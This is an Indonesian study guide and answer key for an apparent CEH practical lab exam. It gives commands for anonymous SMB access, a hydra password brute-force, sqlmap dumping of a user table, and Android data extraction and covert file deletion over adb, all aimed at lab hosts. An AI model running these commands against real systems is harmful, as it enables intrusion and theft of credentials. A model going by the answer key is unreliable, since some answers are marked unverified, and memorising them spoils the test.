```bash
smbclient -L //192.168.10.101/ -N
smbclient //192.168.10.101/<share> -N
get webpent.txt
```

```bash
curl -s http://<website> | grep -i 'meta name="author"'
```

- Nilai content="..." pada <meta name="author"> = jawaban.

---

### Part III · #9 — Kategori CVE tertua (goodshopping.com)  🟡

**Soal (EN):** Investigate the security updates made to www.goodshopping.com over time. Identify the attack category of the oldest Common Vulnerabilities and Exposures (CVEs) that affected the website. (Format: aaaaa-aaaa aaaaaaaaa (AAA))

**Format:** `aaaaa-aaaa aaaaaaaaa (AAA)` &nbsp;·&nbsp; **Jawaban:** **Cross-Site Scripting (XSS)** (verifikasi)

> 🎯 **Cari di output:** Di daftar CVE: baris dengan tanggal/tahun TERLAMA → lihat kolom kategori/Type serangannya.

- Telusuri riwayat CVE situs (CVE Details / NVD / halaman security updates). Ambil CVE tanggal terlama, lihat kategori serangannya.
> ℹ️ _Pola cocok dengan cross-site scripting (XSS). Pastikan dari data CVE asli._

---

### Part III · #10 — Security policy yang hilang (XSS & SQLi)  🟢

**Soal (EN):** Assess the security of www.goodshopping.com. Identify the type of security policies missing to detect and mitigate Cross-Site Scripting (XSS) and SQL Injection attacks. (Format: Aaaaaaa Aaaaaaaa Aaaaaa)

**Format:** `Aaaaaaa Aaaaaaaa Aaaaaa` &nbsp;·&nbsp; **Jawaban:** **Content Security Policy**

> 🎯 **Cari di output:** Di header respons TIDAK ADA baris 'Content-Security-Policy' → itulah policy yang hilang.

```bash
curl -I http://www.goodshopping.com | grep -i "content-security"
```

- Header Content-Security-Policy tidak ada → policy yang hilang = Content Security Policy.

---

### Part III · #11 — Jumlah directory listing (w_report.pdf)  ⚪

**Soal (EN):** A security scan report w_report.pdf was stored on a Windows Server 2019 machine within 192.168.10.0/24. Access the server, retrieve the scan report, and determine the total number of directory listing entries identified on the scanned website. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _hitung di PDF_ (scan live)

> 🎯 **Cari di output:** Di PDF: bagian/temuan 'Directory Listing' → hitung jumlah baris/entry-nya.

- Akses server via SMB/RDP (kredensial yang sudah didapat), salin w_report.pdf.
- Buka PDF → cari bagian Directory Listing → hitung jumlah entry (2 digit).

---

### Part III · #12 — Bruteforce user adam (www.cehorg.com)  ⚪

**Soal (EN):** Perform a bruteforce attack on www.cehorg.com and find the password of user adam. (Format: aaaaaaNNNN)

**Format:** `aaaaaaNNNN` &nbsp;·&nbsp; **Jawaban:** _dari hydra_ (scan live)

> 🎯 **Cari di output:** Hydra: baris '[80][http-post-form] ... login: adam password: ...'.

```bash
hydra -l adam -P ~/rockyou.txt www.cehorg.com http-post-form "/<path-login>:username=^USER^&password=^PASS^:F=<teks-gagal-login>"
```

> ℹ️ _Sesuaikan path, nama field, dan teks gagal login dengan form situs (lihat via browser/Burp)._

---

### Part III · #13 — Jumlah kategori risiko (HTML report)  ⚪

**Soal (EN):** Identify potential vulnerabilities on the moviescope.com website. Determine the number of risk categories. The required HTML file is located on EH Workstation 1. (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** _hitung kategori severity_ (scan live)

> 🎯 **Cari di output:** Di ringkasan report: hitung kategori risk/severity yang tampil (mis. High, Medium, Low, Informational).

- Buka file HTML report (hasil scan) di browser EH WS-1.
- Hitung jumlah kategori risk/severity. Masukkan angkanya.

---

### Part III · #14 — Jumlah user di database (SQL Injection)  ⚪

**Soal (EN):** Perform a SQL Injection attack on www.moviescope.com and find out the number of users available in the database. (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** _hitung baris tabel user_ (scan live)

> 🎯 **Cari di output:** Di akhir dump sqlmap: baris '[N entries]' pada tabel user, atau hitung baris data di tabelnya.

```bash
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --dbs
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" -D moviescope --tables
sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" -D moviescope -T User_Login --dump
```

> ℹ️ _Sesuaikan parameter rentan (id). Hitung jumlah baris tabel user._

---

### Part III · #15 — WASC ID untuk SQL Injection  🟢

**Soal (EN):** Perform a SQL Injection vulnerability scan on the target website www.moviescope.com and determine the WASC ID for SQL Injection. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** **19**

> 🎯 **Cari di output:** Di detail temuan SQL Injection pada report scanner: field 'WASC' = WASC-19 → jawab 19.

- WASC Threat Classification: SQL Injection = WASC-19.

---

<a id="part-iv"></a>

## Part IV

*Hacking Wireless · Mobile · IoT/OT · Cloud · Cryptography*

| # | Topik | Status | Jawaban |
|:--:|---|:--:|---|
| 1 | Decrypt BCtetx.txt | 🟢 | (ryptD3(0d3 |
| 2 | CRC APK berakhir 614c | ⚪ | CRC-32 yang berakhir 614c |
| 3 | Gambar dengan MD5 ...24CCB | ⚪ | nama file hasil match MD5 |
| 4 | Nomor phishing (call log Ruby) | ⚪ | nomor mencurigakan di call log |
| 5 | Severity DoS (Expert Info) | 🟡 | Warning |
| 6 | Alert % High_humidity (MQTT) | ⚪ | nilai % di pesan |
| 7 | Algoritma + hidden text (cryptanalysis) | ⚪ | dari CrypTool |
| 8 | Jumlah file VeraCrypt (MyVeracrypt) | 🟢 | 4 |
| 9 | Country code kontak Maddy | ⚪ | country code nomor Maddy |
| 10 | Topic length High_temperature (MQTT) | ⚪ | field Topic Length |
| 11 | KEYCODE-5 (PhoneSploit) | ⚪ | nilai KEYCODE-5 |
| 12 | Account info di folder Music | 🟢 | 80099889 |
| 13 | HTTP packet/detik (LOIC) | ⚪ | Requests/second di LOIC |
| 14 | File yang diubah (integritas MD5) | ⚪ | file dengan MD5 tidak cocok |
| 15 | Jumlah file VeraCrypt (secret) | 🟢 | 6 |

### Part IV · #1 — Decrypt BCtetx.txt  🟢

**Soal (EN):** An encrypted message BCtetx.txt has been placed on the Android OS. The password to decrypt it is saved on EH-workstation-1 (pawned.txt in documents folder). Decrypt the file and input the extracted information. (Format: *aaaaAN*NaN)

**Format:** `*aaaaAN*NaN` &nbsp;·&nbsp; **Jawaban:** **(ryptD3(0d3**

> 🎯 **Cari di output:** Isi pawned.txt = password-nya. Teks hasil dekripsi BCtetx.txt = jawaban ((ryptD3(0d3).

- Buka pawned.txt (Documents EH WS-1) untuk ambil password, lalu dekripsi BCtetx.txt dengan password itu. Isi = (ryptD3(0d3.

---

### Part IV · #2 — CRC APK berakhir 614c  ⚪

**Soal (EN):** A compromised Android device contains malicious applications. Identify and extract all installed APK files, locate a CRC value ending with '614c', and determine the complete CRC value. (Format: NNaaNNNa)

**Format:** `NNaaNNNa` &nbsp;·&nbsp; **Jawaban:** _CRC-32 yang berakhir 614c_ (scan live)

> 🎯 **Cari di output:** Di output 'unzip -v': kolom PALING KIRI (CRC-32) pada baris file; cari yang berakhir 614c.

```bash
adb devices
adb shell pm list packages -f
adb pull /data/app/<...>/base.apk
unzip -v base.apk | grep -i 614c
```

- Kolom CRC-32 dari unzip -v yang berakhir 614c = jawabannya (8 hex).

---

### Part IV · #3 — Gambar dengan MD5 ...24CCB  ⚪

**Soal (EN):** A ZIP archive signature.zip is stored in Documents folder of EH Workstation-1. Perform a forensic examination to pinpoint the image file associated with an MD5 hash value ending with '24CCB'. Determine the original signature file name. (Format: aN*aaa)

**Format:** `aN*aaa` &nbsp;·&nbsp; **Jawaban:** _nama file hasil match MD5_ (scan live)

> 🎯 **Cari di output:** Output 'md5sum | grep': baris yang muncul → nama file di kolom KANAN (mis. s1.jpg).

```bash
mkdir sig && cd sig && unzip ../signature.zip
md5sum * | grep -i 24ccb
```

- Baris MD5 berakhir 24CCB → nama file-nya jawabannya (mis. s1.jpg).

---

### Part IV · #4 — Nomor phishing (call log Ruby)  ⚪

**Soal (EN):** Investigate a phishing campaign targeting Ruby. Using Ruby's call log stored on an Android device within 192.168.10.0/24, identify the call most likely a phishing attempt and provide the suspected phone number. (Format: +N (NNN) NNN-NNNN)

**Format:** `+N (NNN) NNN-NNNN` &nbsp;·&nbsp; **Jawaban:** _nomor mencurigakan di call log_ (scan live)

> 🎯 **Cari di output:** Di dump call log: kolom 'number' pada entri mencurigakan (berulang/durasi aneh/tak dikenal).

```bash
adb connect <IP-android>:5555
adb shell content query --uri content://call_log/calls --projection number,date,duration,type
```

> ℹ️ _Atau via PhoneSploit menu dump call logs._

---

### Part IV · #5 — Severity DoS (Expert Info)  🟡

**Soal (EN):** Analyse the network capture file And_Dos.pcapng in the Documents directory of EH workstation-2 and identify the severity level/potential impact of the attack performed (perform deep down Expert Info analysis). (Format: Aaaaaaa)

**Format:** `Aaaaaaa` &nbsp;·&nbsp; **Jawaban:** **Warning** (verifikasi)

> 🎯 **Cari di output:** Di panel Expert Information: kolom 'Severity' tertinggi pada grup terkait flood (Warning).

- Wireshark → Analyze → Expert Information → Severity tertinggi pada kelompok terkait flood.
> ℹ️ _Level: Chat / Note / Warning / Error. Format 7 huruf → Warning._

---

### Part IV · #6 — Alert % High_humidity (MQTT)  ⚪

**Soal (EN):** Examine the file MQTT.pcapng in the Home directory of EH Workstation-2. Analyze the packet containing the 'High_humidity' message and determine the alert percentage specified in the message. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _nilai % di pesan_ (scan live)

> 🎯 **Cari di output:** Klik paket High_humidity → detail MQTT → field 'Message' → angka persen di isinya.

- Wireshark → filter mqtt → cari Publish Message yang payload-nya High_humidity.
- Klik paketnya → MQTT → Message → baca nilai persen (NN).

---

### Part IV · #7 — Algoritma + hidden text (cryptanalysis)  ⚪

**Soal (EN):** An attacker sent a file cryt-128-06encr.hex containing a ransom file password, in documents folder of EH-workstation-2. Decrypt it using cryp tool; perform cryptanalysis, identify the algorithm used for file encryption and hidden text. Note: check filename for key length and hex characters. (Format: Aaaaaaa/**aa**aA*a)

**Format:** `Aaaaaaa/**aa**aA*a` &nbsp;·&nbsp; **Jawaban:** _dari CrypTool_ (scan live)

> 🎯 **Cari di output:** Di CrypTool: algoritma 128-bit yang hasil Decrypt-nya jadi teks terbaca = jawaban; teks itu = hidden text.

- Buka file di CrypTool. Petunjuk nama file: key length 128-bit, input hex.
- Coba algoritma 128-bit (AES/Serpent/Twofish) → Decrypt.

---

### Part IV · #8 — Jumlah file VeraCrypt (MyVeracrypt)  🟢

**Soal (EN):** A VeraCrypt volume file 'MyVeracrypt' is stored on the Document folder of EH Workstation-1. Decrypt the encrypted volume and determine the number of files stored in the volume folder. (Hint: Password: veratest). (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** **4**

> 🎯 **Cari di output:** Buka drive VeraCrypt yang ter-mount di File Explorer → hitung jumlah file (4).

- VeraCrypt → Select File → MyVeracrypt → Mount → password veratest.
- Buka drive yang ter-mount → hitung file → 4.

---

### Part IV · #9 — Country code kontak Maddy  ⚪

**Soal (EN):** Retrieve the contacts dump from an ex-employee's Android phone using PhoneSploit, and find the country code of the contact named 'Maddy'. (Use option 'N' in PhoneSploit for next page.) (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _country code nomor Maddy_ (scan live)

> 🎯 **Cari di output:** Di daftar kontak: entri 'Maddy' → kode negara = awalan '+' nomornya (mis. +91 → 91).

- PhoneSploit → connect device → Dump Contacts.
- Telusuri (opsi N = next page) sampai ketemu Maddy → baca country code (NN).

---

### Part IV · #10 — Topic length High_temperature (MQTT)  ⚪

**Soal (EN):** Examine the file MQTT.pcapng in the Home directory of EH Workstation-2. Analyze the packet containing the 'High_temperature' message and determine the topic length. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _field Topic Length_ (scan live)

> 🎯 **Cari di output:** Klik paket High_temperature → detail MQTT → field 'Topic Length' (angka NN).

- Wireshark → filter mqtt → cari Publish Message High_temperature.
- Klik paketnya → di detail MQTT baca field Topic Length (NN).

---

### Part IV · #11 — KEYCODE-5 (PhoneSploit)  ⚪

**Soal (EN):** Attain KEYCODE-5 used in the employees' mobile phone. Note: use option N in PhoneSploit for next page. (Format: Aaaaa*Aaaaaa)

**Format:** `Aaaaa*Aaaaaa` &nbsp;·&nbsp; **Jawaban:** _nilai KEYCODE-5_ (scan live)

> 🎯 **Cari di output:** Di output PhoneSploit: entri berlabel 'KEYCODE-5' → nilai di sampingnya.

- PhoneSploit → connect device → menu daftar keycode/aplikasi (telusuri dengan N).
- Ambil entri KEYCODE-5 → nilainya jawabannya (2 kata).

---

### Part IV · #12 — Account info di folder Music  🟢

**Soal (EN):** An employee saved Confidential access ID in the Music folder of his Android mobile phone. Access the file and delete it covertly. Enter the account information present in the file. Note: Only provide the numeric values. (Format: NNNNNNNN)

**Format:** `NNNNNNNN` &nbsp;·&nbsp; **Jawaban:** **80099889**

> 🎯 **Cari di output:** Isi file di /sdcard/Music → angka 8 digit (80099889). Lalu rm file-nya.

```bash
adb shell ls /sdcard/Music/
adb pull /sdcard/Music/<file>
adb shell rm /sdcard/Music/<file>
```

- Baca isi file → account info numerik = 80099889, lalu hapus (rm) covert.

---

### Part IV · #13 — HTTP packet/detik (LOIC)  ⚪

**Soal (EN):** An attacker initiated a LOIC attack from an employee's Android device. Retrieve the screenshot of the attack using PhoneSploit and determine the number of HTTP packets sent per second. (Format: NN)

**Format:** `NN` &nbsp;·&nbsp; **Jawaban:** _Requests/second di LOIC_ (scan live)

> 🎯 **Cari di output:** Di screenshot LOIC: angka di kolom 'Requests/second' (= HTTP packets per second).

- PhoneSploit → menu Screenshot (screencap) → tarik gambarnya.
- Pada tampilan LOIC di screenshot, baca angka Requests/second.

---

### Part IV · #14 — File yang diubah (integritas MD5)  ⚪

**Soal (EN):** You received a folder named 'Archive' from a vendor. The original MD5 hashes are stored in FileHashes.txt in the Document folder of EH Workstation-2. Compare the hash values and determine the file name that has been tampered with. Note: Exclude the file extension; case-sensitive. (Format: Aaaaaa)

**Format:** `Aaaaaa` &nbsp;·&nbsp; **Jawaban:** _file dengan MD5 tidak cocok_ (scan live)

> 🎯 **Cari di output:** Bandingkan md5sum vs FileHashes.txt: file yang hash-nya BEDA → ambil nama file-nya (tanpa ekstensi).

```bash
cd Archive
md5sum *
```

- Cari file yang MD5-nya tidak cocok dengan FileHashes.txt. Nama file (tanpa ekstensi, case-sensitive) = jawaban.

---

### Part IV · #15 — Jumlah file VeraCrypt (secret)  🟢

**Soal (EN):** A VeraCrypt volume file 'secret' is stored on the Document folder in EH Workstation-2. Decrypt the encrypted volume and determine the number of files stored in the volume. (Hint: Password: test). (Format: N)

**Format:** `N` &nbsp;·&nbsp; **Jawaban:** **6**

> 🎯 **Cari di output:** Buka drive VeraCrypt 'secret' yang ter-mount → hitung jumlah file (6).

- VeraCrypt → Select File → secret → Mount → password test → buka drive → hitung file → 6.

---


## Lisensi

© 2026 **azkakz**. Dibuat oleh azkakz untuk keperluan belajar & mengajar. Dirilis di bawah MIT License.
